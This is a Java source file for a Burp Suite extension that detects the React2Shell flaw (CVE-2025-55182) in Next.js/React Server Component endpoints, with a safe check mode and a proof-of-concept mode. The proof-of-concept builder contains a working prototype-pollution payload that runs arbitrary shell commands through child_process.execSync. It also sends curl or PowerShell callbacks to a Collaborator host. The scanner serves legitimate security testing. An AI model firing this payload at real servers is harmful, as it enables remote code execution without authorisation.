package burp.scanner;

import burp.IBurpExtenderCallbacks;
import burp.IBurpCollaboratorClientContext;
import burp.IBurpCollaboratorInteraction;
import burp.IExtensionHelpers;
import burp.IHttpRequestResponse;
import burp.IHttpService;
import burp.IResponseInfo;
import burp.IScanIssue;
import burp.React2ShellIssue;
import burp.model.ScanOptions;
import burp.model.ScanResult;

import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ThreadFactory;
import java.util.concurrent.TimeUnit;

/**
 * Performs the HTTP checks that detect CVE-2025-55182 (React2Shell).
 *
 * <h3>Thread-safety notes</h3>
 * <ul>
 *   <li>{@link #scheduledExecutor} is used only for Collaborator polling and
 *       is created with a daemon thread so it does not prevent JVM/Burp
 *       shutdown. It must be shut down explicitly via {@link #shutdown()} when
 *       the extension is unloaded.</li>
 *   <li>{@link #scan} may be called concurrently from multiple Burp scanner
 *       threads; the method is stateless (all mutable state is local).</li>
 * </ul>
 */
public class React2ShellScanner {

    private final IBurpExtenderCallbacks callbacks;
    private final IExtensionHelpers helpers;
    private final Random random = new Random();

    /**
     * Issue 3: single-thread scheduled executor used for deferred Collaborator
     * interaction polling. Using a daemon thread ensures the executor does not
     * prevent Burp from shutting down if {@link #shutdown()} is somehow missed.
     */
    private final ScheduledExecutorService scheduledExecutor =
            Executors.newSingleThreadScheduledExecutor(new ThreadFactory() {
                @Override
                public Thread newThread(Runnable r) {
                    Thread t = new Thread(r, "react2shell-collaborator-poller");
                    t.setDaemon(true);
                    return t;
                }
            });

    public React2ShellScanner(IBurpExtenderCallbacks callbacks, IExtensionHelpers helpers) {
        this.callbacks = callbacks;
        this.helpers = helpers;
    }

    /**
     * Shuts down the internal scheduled executor. Must be called from
     * {@code React2ShellTab.shutdown()}, which is itself called from
     * {@code React2ShellExtension.extensionUnloaded()}.
     */
    public void shutdown() {
        scheduledExecutor.shutdownNow();
    }

    /**
     * Executes a scan against the provided service and path using the given options.
     *
     * <p>When {@code basePath} is non-blank (e.g. from Active Scan or context-menu
     * invocations), it takes precedence over {@code options.getPath()} so probes
     * target the scanned request's own endpoint rather than the tab's path field.</p>
     */
    public ScanResult scan(IHttpService service, String basePath, ScanOptions options) {
        String pathToTest = (basePath != null && !basePath.trim().isEmpty())
                ? basePath.trim()
                : (options.getPath() != null && !options.getPath().trim().isEmpty()
                        ? options.getPath().trim()
                        : "/");
        if (!pathToTest.startsWith("/")) {
            pathToTest = "/" + pathToTest;
        }

        IBurpCollaboratorClientContext collaboratorContext = null;
        String collaboratorPayload = null;
        if (options.isUseCollaborator() && options.getMode() == ScanOptions.Mode.POC_REDIRECT) {
            try {
                collaboratorContext = callbacks.createBurpCollaboratorClientContext();
                if (collaboratorContext != null) {
                    collaboratorPayload = collaboratorContext.generatePayload(true);
                }
            } catch (Exception e) {
                callbacks.printError("React2Shell Collaborator initialization failed: " + e.getMessage());
            }
        }

        String resolvedCommand = resolveCommand(options, collaboratorPayload);
        long started = System.nanoTime();
        try {
            Attempt firstAttempt = sendOnce(service, pathToTest, options, resolvedCommand);
            if (firstAttempt == null) {
                return new ScanResult(false, true, "Request failed to send", null,
                        elapsedMs(started), -1, null, pathToTest, resolvedCommand, false, null);
            }
            if (firstAttempt.errored) {
                scheduleCollaboratorCheck(firstAttempt, pathToTest, collaboratorContext,
                        collaboratorPayload, options.getCollaboratorWaitSeconds());
                return toResult(firstAttempt, started, pathToTest, firstAttempt.commandUsed);
            }
            if (firstAttempt.vulnerable || !options.isFollowRedirects()
                    || firstAttempt.statusCode < 300 || firstAttempt.statusCode >= 400
                    || firstAttempt.redirectLocation == null) {
                scheduleCollaboratorCheck(firstAttempt, pathToTest, collaboratorContext,
                        collaboratorPayload, options.getCollaboratorWaitSeconds());
                return toResult(firstAttempt, started, pathToTest, firstAttempt.commandUsed);
            }

            // Follow redirects only when they resolve to the exact same scheme, host, and port.
            String redirectPath = resolveSameOriginRedirect(service, pathToTest, firstAttempt.redirectLocation);
            if (redirectPath == null) {
                scheduleCollaboratorCheck(firstAttempt, pathToTest, collaboratorContext,
                        collaboratorPayload, options.getCollaboratorWaitSeconds());
                return toResult(firstAttempt, started, pathToTest, firstAttempt.commandUsed);
            }

            Attempt redirectedAttempt = sendOnce(service, redirectPath, options, resolvedCommand);
            if (redirectedAttempt == null) {
                scheduleCollaboratorCheck(firstAttempt, pathToTest, collaboratorContext,
                        collaboratorPayload, options.getCollaboratorWaitSeconds());
                return toResult(firstAttempt, started, pathToTest, firstAttempt.commandUsed);
            }
            scheduleCollaboratorCheck(redirectedAttempt, redirectPath, collaboratorContext,
                    collaboratorPayload, options.getCollaboratorWaitSeconds());
            return toResult(redirectedAttempt, started, redirectPath, redirectedAttempt.commandUsed);
        } catch (Exception e) {
            return new ScanResult(false, true, "Unexpected error: " + e.getMessage(), null,
                    elapsedMs(started), -1, null, pathToTest, resolvedCommand, false, null);
        }
    }

    /**
     * Builds a passive-only fingerprint from the given response.
     *
     * <h3>Issue 6 – body allocation order</h3>
     * The response body is now read <em>only after</em> the header loop
     * completes without a match. For the majority of proxied responses (which
     * are not RSC traffic), the header loop fails early and the body string is
     * never allocated, eliminating the unnecessary allocation that occurred on
     * every call in the original code.
     */
    public boolean looksLikeRscEndpoint(IHttpRequestResponse message) {
        if (message == null || message.getResponse() == null) {
            return false;
        }
        IResponseInfo responseInfo = helpers.analyzeResponse(message.getResponse());

        // Issue 6: run the header loop first — return true immediately on match
        // without ever allocating the body string.
        for (String header : responseInfo.getHeaders()) {
            String lower = header.toLowerCase(Locale.ROOT);
            if (lower.startsWith("content-type:") && lower.contains("text/x-component")) {
                return true;
            }
            if (lower.startsWith("x-action-redirect:")
                    || lower.startsWith("rsc-action-id:")
                    || lower.startsWith("next-action:")) {
                return true;
            }
        }

        // Only allocate the body string when no header matched.
        String body = getBodyAsString(message.getResponse(), responseInfo);
        return body.contains("\"resolved_model\"") || body.contains("$@");
    }

    /**
     * Reports a Burp Scanner issue only when the scan confirmed a vulnerability
     * (and did not error), deduplicating against existing issues at the same URL.
     *
     * <p>Passive {@code Information} issues do not suppress reporting a {@code High}
     * issue, and a Collaborator-confirmed finding is still added if only a
     * non-Collaborator {@code High} issue exists at that URL.</p>
     */
    public void reportIssueIfVulnerable(ScanResult result) {
        if (result == null || !result.isVulnerable() || result.isErrored()
                || result.getRequestResponse() == null) {
            return;
        }
        React2ShellIssue candidate = new React2ShellIssue(result.getRequestResponse(), helpers, result);
        URL candidateUrl = candidate.getUrl();
        String prefix = candidateUrl != null
                ? candidateUrl.getProtocol() + "://" + candidateUrl.getHost()
                : null;
        IScanIssue[] existingIssues = callbacks.getScanIssues(prefix);
        if (existingIssues != null) {
            for (IScanIssue existing : existingIssues) {
                if (existing == null) {
                    continue;
                }
                if (!candidate.getIssueName().equals(existing.getIssueName())) {
                    continue;
                }
                if (!React2ShellIssue.sameUrl(existing.getUrl(), candidateUrl)) {
                    continue;
                }
                if (React2ShellIssue.severityRank(existing.getSeverity())
                        < React2ShellIssue.severityRank(candidate.getSeverity())) {
                    continue;
                }
                if (result.isCollaboratorHit() && !React2ShellIssue.isCollaboratorIssue(existing)) {
                    continue;
                }
                return;
            }
        }
        callbacks.addScanIssue(candidate);
    }

    // -----------------------------------------------------------------------
    // Internal helpers
    // -----------------------------------------------------------------------

    private String resolveCommand(ScanOptions options, String collaboratorPayload) {
        if (options.getMode() != ScanOptions.Mode.POC_REDIRECT) {
            return null;
        }
        if (options.isUseCollaborator() && collaboratorPayload != null) {
            return options.isWindowsPayload()
                    ? "powershell -c \"iwr https://" + collaboratorPayload + "\""
                    : "curl https://" + collaboratorPayload;
        }
        return options.getEffectiveCommand();
    }

    private ScanResult toResult(Attempt attempt, long started, String path, String commandUsed) {
        long duration = elapsedMs(started);
        if (attempt.errored) {
            return new ScanResult(false, true, attempt.message, attempt.requestResponse,
                    duration, attempt.statusCode, attempt.evidence, path,
                    commandUsed, attempt.collaboratorHit, attempt.collaboratorEvidence);
        }
        return new ScanResult(attempt.vulnerable, false, attempt.message, attempt.requestResponse,
                duration, attempt.statusCode, attempt.evidence, path,
                commandUsed, attempt.collaboratorHit, attempt.collaboratorEvidence);
    }

    private Attempt sendOnce(IHttpService service, String path, ScanOptions options,
                              String commandToUse) {
        Payload payload = options.getMode() == ScanOptions.Mode.SAFE_CHECK
                ? buildSafePayload()
                : buildPocPayload(commandToUse);

        List<String> headers = buildHeaders(service, path, payload.contentType,
                payload.body.length, options.getExtraHeaders());
        byte[] request = helpers.buildHttpMessage(headers, payload.body);

        IHttpRequestResponse message = callbacks.makeHttpRequest(service, request);
        if (message == null || message.getResponse() == null || message.getResponse().length == 0) {
            IHttpRequestResponse fallback = message != null ? callbacks.saveBuffersToTempFiles(message) : null;
            return new Attempt(false, true, "No response received (timeout or dropped connection).",
                    null, -1, null, null, commandToUse, false, null, fallback);
        }

        IResponseInfo responseInfo = helpers.analyzeResponse(message.getResponse());
        if (responseInfo == null || responseInfo.getStatusCode() <= 0) {
            IHttpRequestResponse fallback = callbacks.saveBuffersToTempFiles(message);
            int badStatus = responseInfo == null ? -1 : responseInfo.getStatusCode();
            return new Attempt(false, true, "No valid HTTP response (timeout or dropped connection).",
                    null, badStatus, null, null, commandToUse, false, null, fallback);
        }

        String body = getBodyAsString(message.getResponse(), responseInfo);
        boolean vulnerable = isVulnerable(responseInfo, body, options.getMode(), commandToUse);

        String redirectLocation = getHeaderValue(responseInfo.getHeaders(), "Location");
        String evidence = buildEvidence(responseInfo, body, options.getMode(), commandToUse);
        String msg = vulnerable
                ? "Endpoint appears vulnerable to React2Shell (CVE-2025-55182)."
                : "No vulnerable behavior observed.";

        IHttpRequestResponse persistent = callbacks.saveBuffersToTempFiles(message);
        return new Attempt(vulnerable, false, msg, persistent, responseInfo.getStatusCode(),
                redirectLocation, evidence, commandToUse, false, null, persistent);
    }

    private List<String> buildHeaders(IHttpService service, String path, String contentType,
                                       int contentLength, Map<String, String> extraHeaders) {
        List<String> headers = new ArrayList<>();
        String normalizedPath = path.startsWith("/") ? path : "/" + path;
        headers.add("POST " + normalizedPath + " HTTP/1.1");
        headers.add("Host: " + formatHostHeader(service));
        headers.add("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 react2shellburp/0.1.3");
        headers.add("Accept: */*");
        headers.add("Content-Type: " + contentType);
        headers.add("Content-Length: " + contentLength);
        headers.add("Next-Action: x");
        headers.add("X-Nextjs-Request-Id: " + randomHex(8));
        headers.add("X-Nextjs-Html-Request-Id: " + randomHex(12));
        headers.add("Connection: close");

        if (extraHeaders != null && !extraHeaders.isEmpty()) {
            for (Map.Entry<String, String> entry : extraHeaders.entrySet()) {
                removeHeader(headers, entry.getKey());
                headers.add(entry.getKey() + ": " + entry.getValue());
            }
        }
        return headers;
    }

    static String formatHostHeader(IHttpService service) {
        String host = service.getHost();
        if (host.contains(":") && !host.startsWith("[")) {
            host = "[" + host + "]";
        }
        int port = service.getPort();
        boolean standardPort = ("http".equalsIgnoreCase(service.getProtocol()) && port == 80)
                || ("https".equalsIgnoreCase(service.getProtocol()) && port == 443)
                || port <= 0;
        return standardPort ? host : host + ":" + port;
    }

    private boolean isVulnerable(IResponseInfo responseInfo, String body,
                                   ScanOptions.Mode mode, String command) {
        if (responseInfo == null) {
            return false;
        }
        switch (mode) {
            case SAFE_CHECK:
                if (responseInfo.getStatusCode() != 500) {
                    return false;
                }
                if (!body.contains("E{\"digest\"")) {
                    return false;
                }
                // Ignore known mitigations to avoid false positives.
                String serverHeader = getHeaderValue(responseInfo.getHeaders(), "Server");
                boolean netlifyMitigated = hasHeader(responseInfo.getHeaders(), "Netlify-Vary");
                if (serverHeader != null) {
                    String serverLower = serverHeader.toLowerCase(Locale.ROOT);
                    if (serverLower.contains("vercel") || serverLower.contains("netlify")) {
                        return false;
                    }
                }
                return !netlifyMitigated;
            case POC_REDIRECT:
                String redirectHeader = getHeaderValue(responseInfo.getHeaders(), "X-Action-Redirect");
                if (redirectHeader == null) {
                    return false;
                }
                // Default math/echo commands return 11111; otherwise just require a redirect action.
                if (command != null
                        && (command.contains("41*271") || command.contains("echo 11111"))
                        && !redirectHeader.contains("11111")) {
                    return false;
                }
                return redirectHeader.contains("/login?a=");
            default:
                return false;
        }
    }

    private String buildEvidence(IResponseInfo responseInfo, String body,
                                  ScanOptions.Mode mode, String command) {
        if (responseInfo == null) {
            return null;
        }
        switch (mode) {
            case SAFE_CHECK:
                if (responseInfo.getStatusCode() == 500 && body.contains("E{\"digest\"")) {
                    return "500 + E{\"digest\" in body suggests unsafe deserialization path.";
                }
                break;
            case POC_REDIRECT:
                String redirectHeader = getHeaderValue(responseInfo.getHeaders(), "X-Action-Redirect");
                if (redirectHeader != null && redirectHeader.contains("/login?a=")) {
                    return "X-Action-Redirect: " + redirectHeader;
                }
                break;
            default:
                break;
        }
        return null;
    }

    private Payload buildSafePayload() {
        String boundary = boundary();
        String body =
                "--" + boundary + "\r\n" +
                "Content-Disposition: form-data; name=\"1\"\r\n\r\n" +
                "{}\r\n" +
                "--" + boundary + "\r\n" +
                "Content-Disposition: form-data; name=\"0\"\r\n\r\n" +
                "[\"$1:aa:aa\"]\r\n" +
                "--" + boundary + "--";
        return new Payload(body.getBytes(StandardCharsets.UTF_8),
                "multipart/form-data; boundary=" + boundary);
    }

    private Payload buildPocPayload(String command) {
        String boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad";
        String cmd = (command == null || command.trim().isEmpty())
                ? ScanOptions.DEFAULT_UNIX_COMMAND
                : command.trim();

        // Escape first for the JS single-quoted execSync('...') argument, then for
        // the surrounding JSON "_prefix":"..." string literal (so quotes/backslashes
        // in commands like `powershell -c "echo 11111"` never break JSON.parse).
        String jsEscaped = cmd
                .replace("\r", " ")
                .replace("\n", " ")
                .replace("\\", "\\\\")
                .replace("'", "\\'");
        String jsonSafeCmd = jsEscaped
                .replace("\\", "\\\\")
                .replace("\"", "\\\"");

        String prefixPayload =
                "var res=process.mainModule.require('child_process').execSync('" + jsonSafeCmd + "')"
                + ".toString().trim().replace(/\\\\n/g,' | ');;throw Object.assign(new Error('NEXT_REDIRECT'),"
                + "{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});";
        String part0 = "{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"reason\":-1,"
                + "\"value\":\"{\\\"then\\\":\\\"$B1337\\\"}\",\"_response\":{\"_prefix\":\""
                + prefixPayload
                + "\",\"_chunks\":\"$Q2\",\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}";

        StringBuilder body = new StringBuilder();
        body.append("--").append(boundary).append("\r\n");
        body.append("Content-Disposition: form-data; name=\"0\"\r\n\r\n");
        body.append(part0).append("\r\n");

        body.append("--").append(boundary).append("\r\n");
        body.append("Content-Disposition: form-data; name=\"1\"\r\n\r\n");
        body.append("\"$@0\"").append("\r\n");

        body.append("--").append(boundary).append("\r\n");
        body.append("Content-Disposition: form-data; name=\"2\"\r\n\r\n");
        body.append("[]").append("\r\n");

        body.append("--").append(boundary).append("--");

        return new Payload(body.toString().getBytes(StandardCharsets.UTF_8),
                "multipart/form-data; boundary=" + boundary);
    }

    // -----------------------------------------------------------------------
    // Collaborator – non-blocking scheduled check (Issue 3)
    // -----------------------------------------------------------------------

    /**
     * Schedules a deferred Collaborator interaction poll using the caller-provided
     * delay from {@link ScanOptions#getCollaboratorWaitSeconds()}.
     *
     * <p>Uses {@link IBurpCollaboratorClientContext#fetchCollaboratorInteractionsFor(String)}
     * so DNS/HTTP interactions are matched accurately by Burp rather than checking
     * whether raw properties contain the full payload hostname.</p>
     */
    private void scheduleCollaboratorCheck(Attempt attempt,
                                            String testedPath,
                                            IBurpCollaboratorClientContext collaboratorContext,
                                            String payload,
                                            long delaySeconds) {
        if (collaboratorContext == null || payload == null) {
            return;
        }

        final IHttpRequestResponse rr = attempt.requestResponse != null
                ? attempt.requestResponse
                : attempt.fallbackRequestResponse;
        if (rr == null) {
            return;
        }
        final String evidence0 = attempt.evidence;
        final int status0 = attempt.statusCode;
        final String command0 = attempt.commandUsed;

        scheduledExecutor.schedule(() -> {
            try {
                List<IBurpCollaboratorInteraction> interactions =
                        collaboratorContext.fetchCollaboratorInteractionsFor(payload);
                if (interactions == null || interactions.isEmpty()) {
                    return;
                }
                List<String> summaries = new ArrayList<>();
                String[] detailProps = {"type", "protocol", "interaction_id", "client_ip", "query_type", "time_stamp"};
                for (IBurpCollaboratorInteraction interaction : interactions) {
                    if (interaction == null) {
                        continue;
                    }
                    List<String> parts = new ArrayList<>();
                    for (String name : detailProps) {
                        String value = interaction.getProperty(name);
                        if (value != null && !value.isEmpty()) {
                            parts.add(name + ": " + value);
                        }
                    }
                    if (parts.isEmpty()) {
                        Map<String, String> all = interaction.getProperties();
                        if (all != null) {
                            for (Map.Entry<String, String> entry : all.entrySet()) {
                                if (!"request".equals(entry.getKey()) && !"response".equals(entry.getKey())
                                        && entry.getValue() != null && !entry.getValue().isEmpty()) {
                                    parts.add(entry.getKey() + ": " + entry.getValue());
                                }
                            }
                        }
                    }
                    summaries.add(parts.isEmpty() ? "interaction recorded" : String.join(", ", parts));
                }
                String collabEvidence = "Collaborator hit (" + interactions.size()
                        + ") for payload " + payload + " -> " + String.join(" | ", summaries);
                String combinedEvidence = evidence0 != null
                        ? evidence0 + " | " + collabEvidence
                        : collabEvidence;
                ScanResult confirmedResult = new ScanResult(
                        true, false,
                        "Endpoint confirmed vulnerable via Collaborator callback.",
                        rr, 0L, status0, combinedEvidence, testedPath, command0, true, collabEvidence);
                reportIssueIfVulnerable(confirmedResult);
                callbacks.printOutput(
                        "React2Shell Collaborator confirmed vulnerability at " + testedPath
                        + " (" + payload + ")");
            } catch (Exception e) {
                callbacks.printError(
                        "React2Shell Collaborator poll failed: " + e.getMessage());
            }
        }, delaySeconds, TimeUnit.SECONDS);
    }

    // -----------------------------------------------------------------------
    // Utility helpers
    // -----------------------------------------------------------------------

    /**
     * Resolves {@code location} against {@code baseService} and {@code currentPath},
     * preserving the original port on relative redirects and returning {@code null}
     * if the redirect points to a different scheme, host, or port.
     */
    static String resolveSameOriginRedirect(IHttpService baseService, String currentPath, String location) {
        if (baseService == null || location == null || location.trim().isEmpty()) {
            return null;
        }
        try {
            String normalizedCurrent = (currentPath == null || currentPath.isEmpty())
                    ? "/"
                    : (currentPath.startsWith("/") ? currentPath : "/" + currentPath);
            int basePort = effectivePort(baseService.getProtocol(), baseService.getPort());
            URL baseUrl = new URL(baseService.getProtocol(), baseService.getHost(), basePort, normalizedCurrent);
            URL resolved = new URL(baseUrl, location.trim());

            if (!baseUrl.getProtocol().equalsIgnoreCase(resolved.getProtocol())) {
                return null;
            }
            if (!baseUrl.getHost().equalsIgnoreCase(resolved.getHost())) {
                return null;
            }
            int resolvedPort = effectivePort(resolved.getProtocol(), resolved.getPort());
            if (basePort != resolvedPort) {
                return null;
            }
            String file = resolved.getFile();
            return (file == null || file.isEmpty()) ? "/" : file;
        } catch (Exception e) {
            return null;
        }
    }

    private static int effectivePort(String protocol, int port) {
        if (port > 0) {
            return port;
        }
        return "https".equalsIgnoreCase(protocol) ? 443 : 80;
    }

    private String getBodyAsString(byte[] message, IResponseInfo info) {
        if (message == null || info == null) {
            return "";
        }
        int offset = info.getBodyOffset();
        if (offset >= message.length) {
            return "";
        }
        return new String(message, offset, message.length - offset, StandardCharsets.ISO_8859_1);
    }

    private String getHeaderValue(List<String> headers, String name) {
        for (String header : headers) {
            int colon = header.indexOf(':');
            if (colon == -1) {
                continue;
            }
            String key = header.substring(0, colon).trim();
            if (key.equalsIgnoreCase(name)) {
                return header.substring(colon + 1).trim();
            }
        }
        return null;
    }

    private boolean hasHeader(List<String> headers, String name) {
        return getHeaderValue(headers, name) != null;
    }

    private void removeHeader(List<String> headers, String name) {
        headers.removeIf(h -> h.toLowerCase(Locale.ROOT).startsWith(
                name.toLowerCase(Locale.ROOT) + ":"));
    }

    private String boundary() {
        return "----React2Shell" + Math.abs(random.nextInt());
    }

    private String randomHex(int bytes) {
        byte[] data = new byte[bytes];
        random.nextBytes(data);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(data);
    }

    private long elapsedMs(long started) {
        return Math.max(1, (System.nanoTime() - started) / 1_000_000);
    }

    // -----------------------------------------------------------------------
    // Inner types
    // -----------------------------------------------------------------------

    private static final class Payload {
        private final byte[] body;
        private final String contentType;

        Payload(byte[] body, String contentType) {
            this.body = body;
            this.contentType = contentType;
        }
    }

    private static final class Attempt {
        private boolean vulnerable;
        private final boolean errored;
        private final String message;
        private final IHttpRequestResponse requestResponse;
        private final IHttpRequestResponse fallbackRequestResponse;
        private final int statusCode;
        private final String redirectLocation;
        private String evidence;
        private final String commandUsed;
        private boolean collaboratorHit;
        private String collaboratorEvidence;

        Attempt(boolean vulnerable, boolean errored, String message,
                IHttpRequestResponse requestResponse, int statusCode,
                String redirectLocation, String evidence, String commandUsed,
                boolean collaboratorHit, String collaboratorEvidence,
                IHttpRequestResponse fallbackRequestResponse) {
            this.vulnerable = vulnerable;
            this.errored = errored;
            this.message = message;
            this.requestResponse = requestResponse;
            this.fallbackRequestResponse = fallbackRequestResponse;
            this.statusCode = statusCode;
            this.redirectLocation = redirectLocation;
            this.evidence = evidence;
            this.commandUsed = commandUsed;
            this.collaboratorHit = collaboratorHit;
            this.collaboratorEvidence = collaboratorEvidence;
        }
    }
}
